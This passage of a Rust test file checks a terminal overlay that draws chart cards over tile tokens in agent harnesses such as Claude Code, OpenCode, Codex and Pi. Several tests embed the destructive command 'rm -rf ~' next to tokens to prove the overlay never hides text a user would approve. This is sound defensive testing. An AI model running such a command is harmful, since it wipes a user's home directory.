    assert_eq!(text(&f, 3).trim(), "┃  Copied to clipboard  ┃");
    // Text right of a token with no box, or a box too near it to be over
    // the conversation, is no block row, as ever.
    for (at, beside) in [
        (60, "Copied to clipboard"),
        (23, "┃ rm -rf ~"),
        (28, "██ rm"),
    ] {
        let mut g = Grid::blank(10, 90);
        put_block(&mut g, 1, 2, &card("00aa11", 5));
        put(&mut g, 3, at, beside);
        assert_eq!(look(&g).blocks.len(), 2, "{beside}");
        assert_eq!(text(&show(&g), 3).trim(), beside);
    }
}

/// What a narrower frame wrapped to the start of a block's rows, and
/// `OpenCode`'s notice after a copy right of some of them: the block is
/// whole, and the box stays.
#[test]
fn a_harness_s_box_right_of_a_row_with_text_left_of_it_leaves_it_a_card_row() {
    let mut g = Grid::blank(10, 90);
    put_block(&mut g, 1, 5, &card("00aa11", 5));
    for y in 1..4 {
        put(&mut g, y, 0, "ll in");
    }
    put(&mut g, 2, 60, "┃                       ┃");
    put(&mut g, 3, 60, "┃  Copied to clipboard  ┃");
    put(&mut g, 4, 60, "┃                       ┃");
    let blocks = look(&g).blocks;
    let shape: Vec<_> = blocks.iter().map(|b| (b.y, b.count, b.first)).collect();
    assert_eq!(shape, [(1, 5, 0)]);
    let row = text(&show(&g), 3);
    let kept = row.starts_with("ll in") && row.trim_end().ends_with("Copied to clipboard  ┃");
    assert!(kept, "{row}");
}

#[test]
fn two_blocks_side_by_side_hide_nothing_and_do_not_overlap() {
    let mut g = Grid::blank(6, 60);
    put_block(&mut g, 0, 0, &card("00aa11", 5));
    for (y, line) in (0u16..).zip(block::lines("a1b2c3", 3, "x", 30)) {
        put(&mut g, y, 22, &line);
    }
    let f = show(&g);
    // Rows with two are none's; those of the taller alone are a card's.
    let rows: Vec<_> = f.bands.iter().map(|b| (b.row, b.rows)).collect();
    assert_eq!(rows, [(3, 2)]);
}

/// The other way round, the taller on the right: what stands left of its
/// first rows is the shorter block, and its own rows below anchor them, so
/// it is whole. The shorter block's rows have text right of them and are
/// none's.
#[test]
fn two_blocks_side_by_side_the_taller_on_the_right_is_whole() {
    let mut g = Grid::blank(6, 60);
    for (y, line) in (0u16..).zip(block::lines("a1b2c3", 3, "x", 20)) {
        put(&mut g, y, 0, &line);
    }
    put_block(&mut g, 0, 22, &card("00aa11", 5));
    let blocks = look(&g).blocks;
    let shape: Vec<_> = blocks
        .iter()
        .map(|b| (b.id.as_str(), b.y, b.col, b.count, b.first))
        .collect();
    assert_eq!(shape, [("00aa11", 0, 22, 5, 0)]);
    let f = show(&g);
    let rows: Vec<_> = f.bands.iter().map(|b| (b.row, b.rows)).collect();
    assert_eq!(rows, [(0, 5)]);
}

/// A row with text left of its token opens a block only through a run of
/// that block's next rows right under it, each with nothing right of its
/// token, down to one of its own: the same card, column and rows. Anything
/// else in the run leaves those rows none's, as in a "Run this command?"
/// screen whose command runs through them.
#[test]
fn rows_with_text_left_of_them_open_a_block_only_where_its_own_rows_anchor_them() {
    let shape = |g: &Grid| -> Vec<(String, u16, u16, u16, u16)> {
        look(g)
            .blocks
            .iter()
            .map(|b| (b.id.clone(), b.y, b.col, b.count, b.first))
            .collect()
    };
    let token = |id: &str, row: u16| format!("[tile:{id} {row:02}/03]");
    let screen = |rows: [(&str, u16, &str); 3]| {
        let mut g = Grid::blank(6, 60);
        put(&mut g, 1, 0, "$");
        for (y, (id, col, after)) in (1u16..).zip(rows) {
            put(&mut g, y, col, &format!("{}{after}", token(id, y)));
        }
        g
    };
    let a = "a1b2c3".to_string();
    // The run reaches the block's own rows: it is whole.
    let whole = screen([("a1b2c3", 2, ""), ("a1b2c3", 2, ""), ("a1b2c3", 2, "")]);
    assert_eq!(shape(&whole), [(a.clone(), 1, 2, 3, 0)]);
    // Text right of a row in the run: only the rows after it are a block.
    let command = screen([
        ("a1b2c3", 2, ""),
        ("a1b2c3", 2, " ; rm -rf ~"),
        ("a1b2c3", 2, ""),
    ]);
    assert_eq!(shape(&command), [(a.clone(), 3, 2, 1, 2)]);
    // The rows below in another column.
    let moved = screen([("a1b2c3", 2, ""), ("a1b2c3", 6, ""), ("a1b2c3", 6, "")]);
    assert_eq!(shape(&moved), [(a, 2, 6, 2, 1)]);
    // The rows below another card's.
    let other = screen([("a1b2c3", 2, ""), ("bbbbbb", 2, ""), ("bbbbbb", 2, "")]);
    assert_eq!(shape(&other), [("bbbbbb".to_string(), 2, 2, 2, 1)]);
}

#[test]
fn the_row_order_names_block_rows_and_fence_rows() {
    let mut g = grid(8, 60, &["above", "```tiles"]);
    put_block(&mut g, 2, 0, &card("00aa11", 5)[..2]);
    put(&mut g, 4, 0, "[tile:00aa");
    g.cursor.row = 7;
    let want = Block {
        id: "00aa11".into(),
        card: named("00aa11"),
        col: 0,
        y: 2,
        count: 2,
        first: 0,
        total: 5,
        folded: false,
    };
    let l = look(&g);
    assert_eq!(l.blocks, [want]);
    assert!(!l.blocks[0].ends());
    assert_eq!(order(&l), "-F00T---");
    // The closing fence, Pi's under the last row typed too, and half of one.
    for (under, want, shown) in [
        ("```", "-F00F---", ""),
        ("``", "-F00T---", "``"),
        ("`", "-F00T---", "`"),
    ] {
        put(&mut g, 4, 0, &format!("{under:<20}"));
        assert_eq!(order(&look(&g)), want, "{under}");
        assert_eq!(text(&show(&g), 4), shown, "{under}");
    }
    put(&mut g, 4, 0, "[tile:00aa");
    put(&mut g, 5, 0, "```");
    assert_eq!(order(&look(&g)), "-F00TF--");
    // Claude's label, with and without its fence.
    let mut g = grid(8, 60, &["above", "", "tiles"]);
    put_block(&mut g, 3, 0, &card("a1b2c3", 3));
    assert_eq!(order(&look(&g)), "---000--", "a plain word is text");
    for c in &mut g.cells[120..125] {
        c.style.attrs = DIM;
    }
    assert_eq!(order(&look(&g)), "--F000--");
    put(&mut g, 1, 0, "```tiles");
    assert_eq!(order(&look(&g)), "-FF000--");
    // Another session's block is a block without a card.
    let mut g = grid(4, 60, &[""]);
    put_block(&mut g, 1, 0, &card("ffffff", 3));
    assert_eq!(order(&look(&g)), "-000");
    assert_eq!(look(&g).blocks[0].card, None);
}

/// A row order as text: the block's number, `F` a fence, `T` being typed.
fn order(look: &Look) -> String {
    look.rows
        .iter()
        .map(|r| match r {
            Row::Text => '-',
            Row::Block(n) => n.to_string().chars().next().unwrap(),
            Row::Fence(_) => 'F',
            Row::Typing => 'T',
        })
        .collect()
}

#[test]
fn a_block_begins_at_its_fence_or_its_first_half_token() {
    let begun = |lines: &[&str], cursor: u16| {
        let mut g = grid(5, 60, lines);
        g.cursor.row = cursor;
        order(&look(&g))
    };
    assert_eq!(begun(&["a", "```tiles"], 4), "-T---");
    assert_eq!(begun(&["a", "```ti"], 4), "-T---");
    assert_eq!(begun(&["```tiles", "[ti"], 4), "TT---");
    assert_eq!(begun(&["a", "[tile:0"], 4), "-T---");
    assert_eq!(begun(&["a", "│ [tile:0     │"], 4), "-T---");
    assert_eq!(begun(&["tiles", "[tile:0"], 4), "TT---");
    // Pi: the closing fence stands before any row is typed.
    assert_eq!(begun(&["```tiles", "", "```", "x"], 4), "TTT--");
    assert_eq!(begun(&["```tiles", "[tile", "```", "x"], 4), "TTT--");
    // A person typing in the agent's input box begins nothing.
    assert_eq!(begun(&["a", "[tile:0"], 1), "-----");
    assert_eq!(begun(&["```", "```rust", "[0]", "```tilesx"], 4), "-----");
}

#[test]
fn claude_s_dim_label_begins_a_block_and_a_plain_word_does_not() {
    let mut g = grid(5, 60, &["a", "", "  tiles"]);
    g.cursor.row = 4;
    assert_eq!(order(&look(&g)), "-----");
    for c in &mut g.cells[2 * 60 + 2..2 * 60 + 7] {
        c.style.attrs = DIM;
    }
    assert_eq!(order(&look(&g)), "--T--");
    // The last line of a listing.
    put(&mut g, 1, 2, "other");
    assert_eq!(order(&look(&g)), "-----");
}

#[test]
fn two_blocks_are_two_and_a_gap_between_rows_parts_a_block() {
    let mut g = Grid::blank(20, 60);
    put_block(&mut g, 1, 0, &card("00aa11", 5));
    put_block(&mut g, 8, 0, &card("a1b2c3", 3));
    let l = card("00aa11", 5);
    put(&mut g, 13, 0, &l[0]);
    put(&mut g, 15, 0, &l[1]);
    let all = look(&g).blocks;
    let shape: Vec<_> = all
        .iter()
        .map(|b| (b.y, b.first, b.count, b.ends()))
        .collect();
    assert_eq!(
        shape,
        [
            (1, 0, 5, true),
            (8, 0, 3, true),
            (13, 0, 1, false),
            (15, 1, 1, false)
        ]
    );
}

#[test]
fn what_is_in_the_side_panel_is_no_block_and_no_marker() {
    let mut g = Grid::blank(8, 60);
    put_block(&mut g, 1, 34, &card("a1b2c3", 3));
    put_block(&mut g, 5, 30, &card("a1b2c3", 1));
    assert!(
        look_at(&g, 32).blocks.is_empty(),
        "a token over the edge is cut"
    );
    let f = show_at(&g, 32);
    assert_eq!(f.bands, []);
}

#[test]
fn a_scrolled_view_shows_no_cursor() {
    let mut g = grid(4, 20, &["a"]);
    g.cursor.shown = true;
    assert!(show(&g).cursor.shown);
    g.up = 3;
    assert!(!show(&g).cursor.shown);
}

#[test]
fn no_grid_however_broken_is_a_panic() {
    for (rows, cols, cells) in [(0, 0, 0), (0, 9, 0), (9, 0, 0), (5, 30, 7), (2, 3, 600)] {
        let g = Grid {
            rows,
            cols,
            cells: vec![Cell::default(); cells],
            cursor: Cursor {
                row: 400,
                col: 400,
                shown: true,
                ..Default::default()
            },
            ..Grid::default()
        };
        for edge in [0, 1, cols, u16::MAX] {
            show_at(&g, edge);
            assert_eq!(look_at(&g, edge).rows.len(), usize::from(rows));
        }
    }
}

#[test]
fn a_screen_of_nothing_but_tokens_asks_for_few_cards_and_is_one_pass() {
    let mut g = Grid::blank(500, 1000);
    for y in 0..500u16 {
        for n in 0..52u16 {
            let id = u32::from(y) * 52 + u32::from(n);
            put(&mut g, y, n * 19, &format!("[tile:{id:06x} 01/02]"));
        }
    }
    let mut asked = 0;
    let mut card = |_: &str| {
        asked += 1;
        None
    };
    let f = place(&g, 1000, &mut card, &mut |_| Show::Blank);
    assert!(f.cells.iter().all(|c| c.text.is_blank()));
    assert!(asked <= MAX_IDS, "{asked}");
    // Half tokens all along each row.
    for y in 0..500u16 {
        put(&mut g, y, 0, &"[t  ".repeat(250));
    }
    sound(&place(&g, 1000, &mut named, &mut |_| Show::Blank));
}

#[test]
fn a_frame_draws_no_more_copies_than_its_limit() {
    let mut g = Grid::blank(200, 60);
    for n in 0..50 {
        put_block(&mut g, n * 4, 0, &card("a1b2c3", 3));
    }
    assert_eq!(show(&g).bands.len(), MAX_COPIES);
}

/// Claude Code 2.1.333's line over a scrolled conversation, as recorded.
const JUMP: &str =
    "\x1b[48;2;55;55;55m\x1b[38;2;255;255;255m Jump to bottom (ctrl+End) \u{2193} \x1b[39m\x1b[49m";

/// A recorded screen of Claude Code's: `rows` of a block of 21 under its
/// label, the last one cut to `cut` characters by [`JUMP`].
fn jumped(id: &str, rows: usize, cut: usize) -> Vec<u8> {
    let mut out =
        "\x1b[?2026h\x1b[2J\x1b[H\x1b[38;2;255;255;255m\u{25cf}\x1b[3G\x1b[39mHere\x1b[8Gis"
            .to_string();
    out.push_str("\r\x1b[2C\x1b[2B\x1b[2mtiles\x1b[22m");
    for n in 1..=rows {
        let row = format!("[tile:{id}\x1b[16G{n:02}/21]");
        // The column move in it is no character of the token's.
        let end = if n < rows {
            row.len()
        } else if cut <= 12 {
            cut
        } else {
            cut + 4
        };
        let _ = write!(out, "\r\x1b[2C\x1b[1B{}", &row[..end]);
    }
    out.push_str(JUMP);
    out.push_str("\x1b[?2026l");
    out.into_bytes()
}

#[test]
fn a_block_row_cut_by_claude_s_jump_line_shows_no_token() {
    // 67 columns, 11 rows and 50 columns, 19 rows are the recorded windows.
    for known in [true, false] {
        for (cols, rows, cut) in [
            (67, 11, 17),
            (50, 19, 9),
            (50, 1, 9),
            (67, 1, 17),
            (70, 21, 18),
            (60, 4, 12),
            (61, 4, 13),
            (44, 8, 6),
            (40, 8, 4),
        ] {
            let mut s = Session::new(30, cols, 21, known, false);
            s.show(&jumped("a1b2c3", rows, cut));
            let last = u16::try_from(rows).unwrap() + 2;
            assert_eq!(
                s.row(last),
                "Jump to bottom (ctrl+End) \u{2193}",
                "{known} {cols} {rows} {cut}"
            );
            let left = text(s.pipe.shown().unwrap(), last).find('J');
            assert_eq!(left, Some(2 + cut + 1), "the line stays in its place");
        }
    }
}

/// `row` under two rows of `a1b2c3`'s block, text from `on` on in a
/// background of its own.
fn over(row: &str, on: usize) -> Grid {
    let mut g = Grid::blank(8, 60);
    put_block(&mut g, 1, 2, &card("a1b2c3", 5)[..2]);
    put(&mut g, 3, 2, row);
    let at = 3 * 60 + 2 + on;
    for c in &mut g.cells[at..at + 12] {
        c.style.bg = Colour::Rgb(55, 55, 55);
    }
    g
}

#[test]
fn only_the_next_token_s_own_beginning_goes_from_under_another_line() {
    for (row, on, left) in [
        // The block's next row, cut: its own cells, and nothing after them.
        ("[tile:a1b2c3 03/0 rm -rf ~", 17, " rm -rf ~"),
        ("[tile:a1 rm -rf ~", 8, " rm -rf ~"),
        ("[t rm -rf ~", 2, " rm -rf ~"),
    ] {
        let f = show(&over(row, on));
        assert_eq!(text(&f, 3).trim(), left.trim(), "{row}");
        assert_eq!(f.row(3)[2 + on], over(row, on).row(3)[2 + on], "{row}");
    }
    for (row, on) in [
        // No token's.
        ("[ -f x ] && rm -rf ~", 1),
        ("[test rm -rf ~", 5),
        // One look: text that begins as a token does.
        ("[tile:a1 rm -rf ~", 30),
        // The line over it does not begin with a blank.
        ("[tile:a1]* rm -rf ~", 8),
        ("[tile:a1rm -rf ~", 8),
        // More than the token is in the first look, or less.
        ("[tile:a1 rm -rf ~", 11),
        ("[tile:a1 rm -rf ~", 6),
        // Not in the block's column.
        (" [tile:a1 rm -rf ~", 9),
        ("$ [tile:a1 rm -rf ~", 10),
    ] {
        let f = show(&over(row, on));
        assert_eq!(text(&f, 3).trim(), row.trim(), "{row} {on}");
    }
    // Another row's, another card's: `[tile:` and six digits, so what fits
    // a token's shape goes as it does anywhere, and nothing after it.
    for (row, on) in [
        ("[tile:a1b2c3 04/0 rm -rf ~", 17),
        ("[tile:a1b2c3 03/9 rm -rf ~", 17),
        ("[tile:ffffff rm -rf ~", 12),
        ("[tile:a1b2c9 rm -rf ~", 12),
    ] {
        let f = show(&over(row, on));
        assert_eq!(text(&f, 3).trim(), "rm -rf ~", "{row} {on}");
        assert_eq!(text(&f, 3).find('r'), Some(2 + on + 1), "{row} {on}");
    }
    // No block's row above, or the block's end.
    let mut g = over("[tile:a1 rm -rf ~", 8);
    put(&mut g, 2, 0, &" ".repeat(60));
    assert_eq!(text(&show(&g), 3).trim(), "[tile:a1 rm -rf ~");
    let mut g = over("[tile:a1 rm -rf ~", 8);
    put_block(&mut g, 1, 2, &card("a1b2c3", 2));
    assert_eq!(text(&show(&g), 3).trim(), "[tile:a1 rm -rf ~");
    // Something left of it.
    let mut g = over("[tile:a1 rm -rf ~", 8);
    put(&mut g, 3, 0, "$");
    assert_eq!(text(&show(&g), 3).trim(), "$ [tile:a1 rm -rf ~");
}

/// A small generator of its own, so a failure names its seed.
struct Rand(u64);

impl Rand {
    fn up_to(&mut self, n: u16) -> u16 {
        self.0 ^= self.0 << 13;
        self.0 ^= self.0 >> 7;
        self.0 ^= self.0 << 17;
        u16::try_from(self.0 % u64::from(n.max(1))).unwrap_or(0)
    }
}

/// One random write of an agent's on `screen`.
fn scribble(screen: &mut Grid, r: &mut Rand) {
    let ids = ["a1b2c3", "00aa11", "bbbbbb", "ffffff"];
    let scraps = [
        "[t",
        "[tile:",
        "[tile:a1b2",
        "```tiles",
        "```",
        "tiles",
        "│ ",
        "漢字",
        "é… +3 lines",
        "[tile:a1b2c3 0",
        " ",
        "]",
        "0",
        "a",
        ":",
    ];
    let (y, x) = (r.up_to(screen.rows), r.up_to(screen.cols));
    let id = usize::from(r.up_to(4));
    match r.up_to(8) {
        0 => put_block(screen, y, x / 4, &card(ids[id], r.up_to(6) + 1)),
        1 => put_block(screen, y, x / 8, &card(ids[id % 2], [3, 5][id % 2])),
        2 => {
            let line = &card(ids[id], 3)[usize::from(r.up_to(3))];
            let end = r.up_to(u16::try_from(line.len()).unwrap() + 1);
            put(screen, y, x, &line[..usize::from(end)]);
        }
        3 => put(screen, y, x, scraps[usize::from(r.up_to(15))]),
        4 => put(screen, y, x, &" ".repeat(usize::from(r.up_to(30)))),
        5 => {
            // One line up, as a terminal scrolls.
            let w = usize::from(screen.cols);
            screen.cells.drain(..w);
            screen.cells.extend(vec![Cell::default(); w]);
        }
        6 => screen.cursor.row = y,
        _ => put(screen, y, 0, &card(ids[id % 2], 3)[usize::from(r.up_to(3))]),
    }
}

#[test]
fn no_frame_holds_marker_text_on_sixty_random_streams() {
    let mut bands = 0;
    for seed in 1..=60u64 {
        let mut r = Rand(seed.wrapping_mul(0x9e37_79b9_7f4a_7c15));
        let (rows, cols) = (1 + r.up_to(30), 1 + r.up_to(90));
        let mut screen = Grid::blank(rows, cols);
        for step in 0..80 {
            scribble(&mut screen, &mut r);
            mend(&mut screen);
            let edge = [cols, cols / 2, cols.saturating_sub(5)][usize::from(r.up_to(3))];
            let mut all = |_: &Block| Show::Band { step: 1, steps: 9 };
            let f = place(&screen, edge, &mut named, &mut all);
            let again = place(&screen, edge, &mut named, &mut all);
            assert!(f == again, "seed {seed} step {step}: not deterministic");
            bands += f.bands.len();
            let caught = std::panic::catch_unwind(|| sound(&f));
            assert!(caught.is_ok(), "seed {seed} step {step}");
            let lost = hidden(&screen, &f, edge);
            assert!(lost.is_empty(), "seed {seed} step {step}: {lost:?}");
        }
    }
    assert!(bands > 200, "the streams hold cards: {bands}");
}

#[test]
fn no_frame_holds_marker_text_on_sixty_random_streams_through_the_memory_terminal() {
    let moves = [
        "\x1b[H",
        "\x1b[2J",
        "\x1b[K",
        "\x1b[A",
        "\x1b[5C",
        "\r\n",
        "\n",
        "\r",
        "\x1b[3;9r",
        "\x1b[r",
        "\x1b[M",
        "\x1b[L",
        "\x1b[2P",
        "\x1b[?1049h",
        "\x1b[?1049l",
        "\x1b[44m",
        "\x1b[m",
        "漢字",
        "```tiles\r\n",
        "```\r\n",
    ];
    let mut bands = 0;
    for seed in 1..=60u64 {
        let mut r = Rand(seed.wrapping_mul(0xd134_2543_de82_ef95));
        let (rows, cols) = (2 + r.up_to(40), 2 + r.up_to(100));
        let mut memory = Vt100Memory::new(rows, cols);
        let mut grid = Grid::default();
        for step in 0..60 {
            let id = usize::from(r.up_to(4));
            let (id, n) = [("a1b2c3", 3), ("00aa11", 5), ("bbbbbb", 2), ("ffffff", 4)][id];
            let block = card(id, n).join("\r\n");
            // Cut anywhere, as a read from a pty is.
            let end = r.up_to(u16::try_from(block.len()).unwrap() * 2);
            let end = usize::from(end).min(block.len());
            memory.feed(moves[usize::from(r.up_to(20))].as_bytes());
            memory.feed(&block.as_bytes()[..end]);
            memory.grid(&mut grid);
            let edge = [cols, cols / 2][usize::from(r.up_to(2))];
            let mut all = |_: &Block| Show::Band { step: 9, steps: 9 };
            let f = place(&grid, edge, &mut named, &mut all);
            bands += f.bands.len();
            let caught = std::panic::catch_unwind(|| sound(&f));
            assert!(caught.is_ok(), "seed {seed} step {step}");
            let lost = hidden(&grid, &f, edge);
            assert!(lost.is_empty(), "seed {seed} step {step}: {lost:?}");
        }
    }
    assert!(bands > 200, "the streams hold cards: {bands}");
}

/// Every string of a JSON value.
fn strings(v: &serde_json::Value, out: &mut Vec<String>) {
    match v {
        serde_json::Value::String(s) => out.push(s.clone()),
        serde_json::Value::Array(a) => a.iter().for_each(|v| strings(v, out)),
        serde_json::Value::Object(o) => o.values().for_each(|v| strings(v, out)),
        _ => {}
    }
}

#[test]
fn the_hostile_corpus_beside_tokens_loses_no_character_with_a_card_and_with_none() {
    let json = include_str!("../../../../fixtures/hostile/text.json");
    let mut corpus = Vec::new();
    strings(&serde_json::from_str(json).unwrap(), &mut corpus);
    assert!(corpus.len() > 10);
    let carriers = [
        "X",
        "X [tile:ID 01/03]",
        "[tile:ID 01/03] X",
        "[tile:ID 01/03]X",
        "[tile:ID 02/03] X",
        "[tile:ID 01/03] Weekly signupsX",
        "[tile:ID 01/03] Weekly signups X",
        "│ X [tile:ID 01/03] │",
        "```X\r\n[tile:ID 01/03] Weekly signups\r\n```X",
        "X```tiles\r\n[tile:ID 01/03]",
        "[tile:X",
        "X [tile:ID 0",
        "tiles X\r\n[tile:ID 01/03]",
    ];
    for text in &corpus {
        for carrier in carriers {
            for id in ["a1b2c3", "000000"] {
                let mut memory = Vt100Memory::new(8, 90);
                let bytes = carrier.replace('X', text).replace("ID", id);
                memory.feed(bytes.as_bytes());
                let mut g = Grid::default();
                memory.grid(&mut g);
                for edge in [90, 30] {
                    let mut all = |_: &Block| Show::Band { step: 0, steps: 0 };
                    let f = place(&g, edge, &mut named, &mut all);
                    let lost = hidden(&g, &f, edge);
                    assert!(lost.is_empty(), "{bytes:?}: {lost:?}");
                    sound(&f);
                }
            }
        }
    }
}

/// The grid's own rule, which a write over half a wide character breaks.
fn mend(g: &mut Grid) {
    let w = usize::from(g.cols);
    for at in 0..g.cells.len() {
        let x = at % w;
        let whole = match g.cells[at].width {
            2 => x + 1 < w && g.cells[at + 1].width == 0,
            0 => x > 0 && g.cells[at - 1].width == 2,
            _ => true,
        };
        if !whole {
            g.cells[at] = Cell::blank(g.cells[at].style.bg);
        }
    }
}

// How each harness draws a block, from recorded sessions (OpenCode 1.19.6,
// Claude Code 2.1.333, Codex, Pi 1.7.0 in kitty), the cards' rows made up.

/// One harness's drawing of a block.
struct Drawn {
    name: &'static str,
    /// What an empty row is drawn with.
    page: &'static str,
    /// What stands before a token, and after it.
    before: &'static str,
    after: &'static str,
    /// The column a token stands in.
    col: u16,
    /// The rows above and below the block that are part of it, if any.
    above: Option<&'static str>,
    below: Option<&'static str>,
}

const STYLES: [Drawn; 4] = [
    Drawn {
        name: "opencode",
        page: "\x1b[38;2;255;255;255;48;2;10;10;10m\x1b[K",
        before: "     \x1b[38;2;238;238;238m",
        after: "\x1b[38;2;255;255;255m",
        col: 5,
        above: None,
        below: None,
    },
    Drawn {
        name: "claude",
        page: "\x1b[m\x1b[K",
        before: "\x1b[2C",
        after: "",
        col: 2,
        above: Some("\x1b[2C\x1b[2mtiles\x1b[22m"),
        below: None,
    },
    Drawn {
        name: "codex",
        page: "\x1b[m\x1b[K",
        before: " \x1b[C",
        after: "",
        col: 2,
        above: None,
        below: None,
    },
    Drawn {
        name: "pi",
        page: "\x1b[m\x1b[K",
        before: "   \x1b[38;2;94;178;133m",
        after: "\x1b[m",
        col: 3,
        above: Some(" \x1b[38;2;150;159;164m```tiles\x1b[m"),
        below: Some(" \x1b[38;2;150;159;164m```\x1b[m"),
    },
];

impl Drawn {
    /// `lines` as screen rows from row `top`, a whole screen of `rows`.
    fn screen(&self, rows: u16, top: i32, lines: &[String]) -> Vec<u8> {
        let mut out = String::from("\x1b[?2026h\x1b[2J");
        for y in 0..rows {
            let n = usize::try_from(i32::from(y) - top).ok();
            let line = n.and_then(|n| lines.get(n)).map_or("", String::as_str);
            let y = y + 1;
            let _ = write!(out, "\x1b[{y};1H{}{line}", self.page);
        }
        out.push_str("\x1b[?2026l");
        out.into_bytes()
    }

    /// A block's rows as this harness draws them, and how many stand above
    /// its first.
    fn block(&self, id: &str, rows: u16) -> (Vec<String>, u16) {
        let mut out: Vec<String> = self.above.iter().map(|s| (*s).to_string()).collect();
        let over = u16::try_from(out.len()).unwrap();
        for line in card(id, rows) {
            out.push(format!("{}{line}{}", self.before, self.after));
        }
        out.extend(self.below.iter().map(|s| (*s).to_string()));
        (out, over)
    }

    fn text(&self, text: &str) -> String {
        format!("{}{text}{}", self.before, self.after)
    }
}

/// A session of one screen size.
struct Session {
    pipe: Pipe,
    seen: vt100::Parser,
    deck: Cards,
    now: Duration,
}

impl Session {
    fn new(rows: u16, cols: u16, card_rows: u16, known: bool, panel: bool) -> Self {
        let sink = Box::new(Placeholder::new(true, 8));
        let panel = panel.then_some((120, 42));
        let mut pipe = Pipe::new((rows, cols), Facts::default(), sink, panel);
        pipe.scene.entrance(Some((10, 50)), 8);
        let mut seen = vt100::Parser::new(rows, cols, 0);
        seen.process(&pipe.enter());
        let deck = Cards::of(card_rows, known);
        let now = Duration::ZERO;
        Self {
            pipe,
            seen,
            deck,
            now,
        }
    }

    /// The frame two seconds after `bytes`, every frame on the way checked:
    /// each band as row, column, rows, first and columns.
    fn show(&mut self, bytes: &[u8]) -> Vec<(u16, u16, u16, u16, u16)> {
        self.pipe.feed(bytes, self.now);
        let end = self.now + Duration::from_secs(2);
        while let Some(due) = self
            .pipe
            .due()
            .map(|d| d.max(self.now))
            .filter(|d| *d < end)
        {
            let out = self.pipe.frame(&mut self.deck, due);
            self.now = due + Duration::from_millis(1);
            self.seen.process(&out);
            sound(self.pipe.shown().unwrap());
            for line in self.seen.screen().contents().lines() {
                assert!(!marker(line), "on the terminal: {line:?}");
            }
        }
        self.now = end;
        let f = self.pipe.shown().unwrap();
        assert!(!f.held, "settled");
        f.bands
            .iter()
            .inspect(|b| assert_eq!(b.step, b.steps, "settled"))
            .map(|b| (b.row, b.col, b.rows, b.first, b.cols))
            .collect()
    }

    fn row(&self, y: u16) -> String {
        text(self.pipe.shown().unwrap(), y).trim().to_string()
    }
}

#[test]
fn in_each_harness_the_same_card_twice_is_two_bands_and_its_fence_rows_are_blank() {
    for s in &STYLES {
        let (block, over) = s.block("c0ffee", 5);
        let mut all = vec![s.text("Here is the chart.")];
        all.extend(block.clone());
        all.push(s.text("And again:"));
        all.extend(block.clone());
        all.push(s.text("The reply goes on."));
        let mut lab = Session::new(24, 100, 5, true, false);
        let size = u16::try_from(block.len()).unwrap();
        let (a, b) = (3 + over, 4 + size + over);
        let want = [(a, s.col, 5, 0, 56), (b, s.col, 5, 0, 56)];
        assert_eq!(lab.show(&s.screen(24, 2, &all)), want, "{}", s.name);
        for y in 3..3 + size {
            assert_eq!(lab.row(y), "", "{} row {y}", s.name);
        }
        assert_eq!(lab.row(2), "Here is the chart.", "{}", s.name);
        assert_eq!(lab.row(3 + size), "And again:", "{}", s.name);
    }
}

#[test]
fn in_each_harness_a_block_cut_by_the_screen_s_edges_keeps_its_rows() {
    for s in &STYLES {
        let (block, over) = s.block("c0ffee", 21);
        let mut lab = Session::new(24, 100, 21, true, false);
        // Whole first, then scrolled through the screen a row at a time.
        let whole = lab.show(&s.screen(24, 0, &block));
        assert_eq!(whole, [(over, s.col, 21, 0, 56)], "{}", s.name);
        for top in (-20..=23).rev() {
            let top = top - i32::from(over);
            let bands = lab.show(&s.screen(24, top, &block));
            let first = top + i32::from(over);
            let from = u16::try_from(first.max(0)).unwrap();
            let cut = u16::try_from((-first).max(0)).unwrap();
            let rows = (21 - cut).min(24 - from);
            let want = [(from, s.col, rows, cut, 56)];
            assert_eq!(bands, want, "{} top {top}", s.name);
        }
    }
}

#[test]
fn in_each_harness_a_block_cut_by_the_input_box_keeps_its_rows_once_shown() {
    for s in &STYLES {
        let (block, over) = s.block("c0ffee", 9);
        let mut lab = Session::new(24, 100, 9, true, false);
        lab.show(&s.screen(24, 2, &block));
        // The last four rows are the agent's box.
        let mut lines: Vec<String> = vec![String::new(); 15];
        lines.extend(block.iter().take(5 + usize::from(over)).cloned());
        lines.truncate(20);
        let shown = u16::try_from(lines.len()).unwrap() - 15 - over;
        lines.resize(20, String::new());
        lines.push("\x1b[38;2;136;136;136m────────────────".into());
        lines.push("❯ ".into());
        let want = [(15 + over, s.col, shown, 0, 56)];
        assert_eq!(lab.show(&s.screen(24, 0, &lines)), want, "{}", s.name);
    }
}

#[test]
fn in_each_harness_an_unknown_card_and_another_session_s_are_blank_rows() {
    for s in &STYLES {
        let (block, over) = s.block("c0ffee", 5);
        let mut lab = Session::new(16, 100, 5, false, false);
        let mut all = vec![s.text("above")];
        all.extend(block);
        all.push(s.text("below"));
        lab.pipe.feed(&s.screen(16, 0, &all), lab.now);
        // However long it takes to be given up as held.
        for _ in 0..40 {
            lab.now += Duration::from_millis(200);
            let out = lab.pipe.frame(&mut lab.deck, lab.now);
            lab.seen.process(&out);
        }
        let f = lab.pipe.shown().unwrap();
        assert!(!f.held && f.bands.is_empty(), "{}", s.name);
        for n in 0..5 {
            let y = 1 + over + n;
            assert_eq!(text(f, y).trim(), "", "{} row {y}", s.name);
        }
    }
}

#[test]
fn in_each_harness_a_narrow_window_cuts_the_card_and_never_shows_a_token() {
    for s in &STYLES {
        let (block, over) = s.block("c0ffee", 5);
        for cols in (1..=100).rev() {
            let mut lab = Session::new(16, cols, 5, true, false);
            let bands = lab.show(&s.screen(16, 2, &block));
            // A window too narrow for a token has no card.
            let wide = cols >= s.col + 19;
            let want = wide.then(|| (2 + over, s.col, 5, 0, 56.min(cols.saturating_sub(s.col))));
            let want: Vec<_> = want.into_iter().collect();
            assert_eq!(bands, want, "{} {cols} columns", s.name);
        }
    }
}

#[test]
fn opencode_s_side_panel_keeps_its_text_and_the_card_stops_at_it() {
    let s = &STYLES[0];
    for cols in [121, 130, 140, 160, 179] {
        let edge = cols - 42;
        let (mut block, _) = s.block("c0ffee", 5);
        for (n, line) in block.iter_mut().enumerate() {
            let _ = write!(
                line,
                "\x1b[{};{}H\x1b[48;2;20;20;20m  Context {n} [t [tile:c0ffee 0",
                n + 3,
                edge + 1
            );
        }
        let mut lab = Session::new(16, cols, 5, true, true);
        let want = [(2, 5, 5, 0, 56.min(edge - 5))];
        assert_eq!(lab.show(&s.screen(16, 2, &block)), want, "{cols}");
        assert!(lab.row(3).starts_with("Context 1"), "{:?}", lab.row(3));
    }
}

#[test]
